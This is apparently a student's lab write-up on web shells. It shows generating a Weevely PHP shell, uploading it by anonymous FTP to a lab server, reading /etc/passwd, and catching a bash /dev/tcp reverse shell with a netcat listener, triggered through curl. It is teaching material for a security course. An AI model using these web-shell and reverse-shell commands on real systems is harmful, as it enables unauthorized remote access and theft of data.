# Class Activity 8.1 - Weevely

### Setup
```bash
weevely generate (password) webshell.php

# Uploading to Target Server
ftp anonymous@10.0.5.25 # then hit enter to login
cd upload
put webshell.php # your name of webshell you created
```
<img width="724" height="81" alt="image" src="https://github.com/user-attachments/assets/7b8a4e17-8fa0-4e71-9705-f382ccf2be43" />
<img width="405" height="210" alt="image" src="https://github.com/user-attachments/assets/fb41ae1d-ad9e-4f82-902e-8468828f62c9" />
<img width="901" height="170" alt="image" src="https://github.com/user-attachments/assets/1a85b46b-4e1f-4c02-a425-2a82e6bf7b7f" />

Afterwards:

`weevely http://10.0.5.25/upload/webshell.php (password)`

<img width="698" height="313" alt="image" src="https://github.com/user-attachments/assets/17735ea5-9d73-4284-8f9e-431c4092e1e3" />

I'm in.  
From here you have complete access inside the server and are free to do whatever you want. Below I was able to cat the /etc/passwd file.  
<img width="449" height="147" alt="image" src="https://github.com/user-attachments/assets/9db6ffdc-4053-453f-b961-122fea218ae5" />

## Reflection
This was a great tool to get familiar with, it helps a lot with getting familiar uploading weevely PHP agent to a target web server to get remote shell access to it. At first it was a bit confusing with navigating through but it is super simple.

# Class Activity 8.2 - Web Shells

We need to know how to take advantage of our shells. No matter where we upload them, here's how we can use them.
```bash
nc -nvlp 4449
```
`nvlp` is for netcat to not resolve specific domain names, activating verbose printing, listening and doing so on a specific port. We used 4449.
Login to rocky with cyber.local credentials `dylan.pallatroni@cyber.local@10.0.17.200`

Once logged in, make sure you have another terminal open with the netcat command listening. Run `/bin/bash -i >& /dev/tcp/10.0.17.XXX/4449 -0>&1` but replace `XXX` with the last numbers in your IP address. Once you run this command you should be reversed connected in from the other terminal.

## Script
Create this script below in a `.php` file.
```
/bin/bash -i >& /dev/tcp/10.0.17.XXX/4449 -0>&1
```
This allows us to use bash, so we can echo it locally and upload it to a vulnerable server.
```bash
ftp anonymous@10.0.5.25 # hit enter to login
bin
cd upload
put myscriptfile.php
exit
```
We should also give it all permissions with `chmod 777`.
`curl http://10.0.5.25/upload/webshell.php?cmd=chmod+777+./myscriptfile.php`

Afterwards you can run your script:
`curl http://10.0.5.25/upload/webshell.php?cmd=./myscriptfile.php`

Make sure you have a netcat running in another terminal listening for port 4449:
<img width="463" height="147" alt="image" src="https://github.com/user-attachments/assets/2c921c0e-021f-447f-9b19-40ae4b903ef0" />
